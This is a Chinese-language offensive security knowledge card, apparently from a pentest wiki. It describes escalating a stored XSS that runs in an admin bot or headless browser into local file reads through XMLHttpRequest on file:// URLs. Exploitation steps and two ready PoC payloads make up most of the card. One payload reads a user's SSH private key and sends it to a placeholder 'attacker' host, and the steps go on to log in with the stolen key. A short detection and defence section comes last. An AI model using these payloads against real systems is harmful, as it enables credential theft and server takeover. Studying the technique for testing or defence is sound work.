---
id: web-generic-xss-xhr-file-protocol-local-file-read
title: 管理端 XSS 借 XHR 读取 file:// 本地文件：在浏览器所在主机上取 /etc/passwd 与 SSH 私钥
type: scenario
domain: web
path: web/generic/xss
technique: xss-xhr-file-protocol-local-file-read
tags:
- xss
- xhr
- file-protocol
- local-file-read
- admin-bot
- credential-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1201
  verified_at: '2026-12-14T01:04:35+08:00'
  notes: 已对照原文与7张截图核对：Title注入document.write(Date())确认XSS、iframe file://无回显、XHR file:///etc/passwd回显dnsmasq/sshd/reader等行、本地直接打开iframe可显示而经http访问为空，均与卡片一致；卡片已写明浏览器版本相关边界，confidence medium合理；无比赛名与source字段。
url: /docs/web/generic/xss/web-generic-xss-xhr-file-protocol-local-file-read/
draft: false
kb_aliases:
- XHR 读取本地文件
- file:// XHR XSS
- XMLHttpRequest file 协议
- XSS 读 /etc/passwd
- XSS 窃取 SSH 私钥
- 浏览器本地文件读取
---

## 一句话结论

当存储型 XSS 会在目标主机本机运行的浏览器（管理员机器人、无头浏览器、服务器桌面浏览器）中执行时，注入的 JS 可用 `XMLHttpRequest` 直接 GET `file:///etc/passwd`，在 `onload` 里 `document.write(this.responseText)` 回显或外带，读取浏览器所在主机的本地文件；同一方法可读取用户的 SSH 私钥（`~/.ssh/id_rsa`）进而登录服务器，把 XSS 升级为本地文件读取与凭据窃取。

## 原理

- **XHR 支持非 HTTP 协议**：XMLHttpRequest 按规范可以请求 `file://`、`ftp://` 等协议，并不限于 HTTP(S)。是否放行由浏览器的同源/协议策略决定。
- **谁在执行 XSS 决定读到谁的文件**：`file://` 读取的是执行 JS 的浏览器所在主机的文件系统。若 XSS 在服务器本机的管理员机器人/无头浏览器里触发，读到的就是服务器本地文件（原文实测读到 `/etc/passwd` 的 dnsmasq/sshd/reader 等条目）；若在攻击者自己的浏览器触发，读到的只是攻击者本机，没有价值——因此该手法与「管理端 XSS + 本机浏览器触发」强绑定。
- **回显与外带**：攻击者若能以管理员身份自己触发（已拿到后台权限），`document.write(this.responseText)` 即可在页面直接看到文件内容；真实场景应把 `responseText` 外带到攻击者服务器（`new Image().src=...`/fetch），因为触发者是管理员或机器人。
- **iframe 与 XHR 的差异**：原文实测在 http 页面里嵌入 `<iframe src="file:///etc/passwd">` 不渲染（本地文件同源策略拦截，页面为空），但同一环境下 XHR `file://` 成功返回内容——能否读取取决于浏览器对 XHR 协议/同源的检查，不能以 iframe 失败推断 XHR 失败。
- **浏览器差异是主要边界**：现代桌面浏览器默认禁止 http(s) 页面发起 `file://` XHR（Chrome 报 "Cross origin requests are only supported for protocol schemes: http, data, ..."），但旧版浏览器、无头/自动化环境、页面自身以 file:// 加载、或特制配置下可放行；原文测试环境实测成功，利用前需按目标环境验证。

## 触发条件

- 存在会在目标主机本机浏览器中执行的 XSS（管理员机器人/无头浏览器/服务器上的浏览器；或攻击者已拿到后台权限且能触发）。
- 该浏览器允许从当前页面上下文发起 `file://` XHR（需实测；现代桌面浏览器多默认阻止）。
- XSS 注入点对长度限制不严，或可改为加载外部 JS 文件承载 payload。
- 攻击者能查看回显（自己有后台权限）或具备外带通道。

## 利用步骤

1. 确认 XSS 触发位置：谁打开页面、浏览器运行在哪台主机（决定 `file://` 读到谁的磁盘）。
2. 最小验证：注入
   ```html
   <script>
   x=new XMLHttpRequest;
   x.onload=function(){document.write(this.responseText)};
   x.open("GET","file:///etc/passwd");
   x.send();
   </script>
   ```
   观察页面是否输出本地文件内容。
3. 读取高价值文件：`~/.ssh/id_rsa`、`/etc/passwd`、应用配置、浏览器凭据库等（Linux 路径；Windows 用 `file:///C:/Users/...`）。
4. 内容外带或直接使用：SSH 私钥保存后 `ssh -i` 登录；回显内容过长时把 payload 写入外部 JS 文件，用 `<script src=...>` 引入。

## PoC

```html
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write(this.responseText)};
x.open("GET","file:///etc/passwd");
x.send();
</script>
```

```html
<!-- 读取 SSH 私钥并外带（触发者为管理员/机器人时） -->
<script>
x=new XMLHttpRequest;
x.onload=function(){new Image().src="http://attacker/?k="+encodeURIComponent(this.responseText)};
x.open("GET","file:///home/reader/.ssh/id_rsa");
x.send();
</script>
```

说明：payload 取自原文实测（页面回显了 /etc/passwd），外带写法为通用扩展；未在本机复跑。浏览器对 file:// XHR 的限制因版本/环境而异。

## 变体与关联

- [[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]：读到内容后的外带通道（图片信标/JSONP/随机切换）。
- [[web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil]]：无头管理员机器人场景与站内回显思路，可结合本卡做无出网回显。
- [[web-generic-xss-wkhtmltopdf-local-file-read-shadow-login]]、[[web-generic-xss-pdf-renderer-option-injection-enable-local-file-access]]：服务端 PDF 渲染器读本地文件，属服务端渲染链路，与本卡的浏览器 XHR 通道不同。
- 变体：`file:///` 可换成 Windows 盘符路径；`document.write` 可换成 `innerText` 或外带；`fetch` 不支持 file://，仍以 XHR 为主。
- 边界：现代浏览器默认阻止 http→file 的 XHR、无回显通道、XSS 只在攻击者浏览器执行时无效。

## 检测与防御

- **XSS 根因**：对所有输出做上下文编码，管理端展示用户内容时转义；CSP 限制脚本与 connect 目标。
- **运行环境隔离**：管理员机器人/无头浏览器放在无敏感文件的沙箱/容器中运行，最小化磁盘上的凭据；机器人访问的页面与生产凭据隔离。
- **凭据保护**：SSH 私钥加口令、限制可登录来源；服务器上避免存放明文凭据。
- **检测**：页面/日志中出现 `file://` 请求、`XMLHttpRequest` 读取本地路径的特征；浏览器侧可在受控环境开启策略审计；机器人异常外连告警。
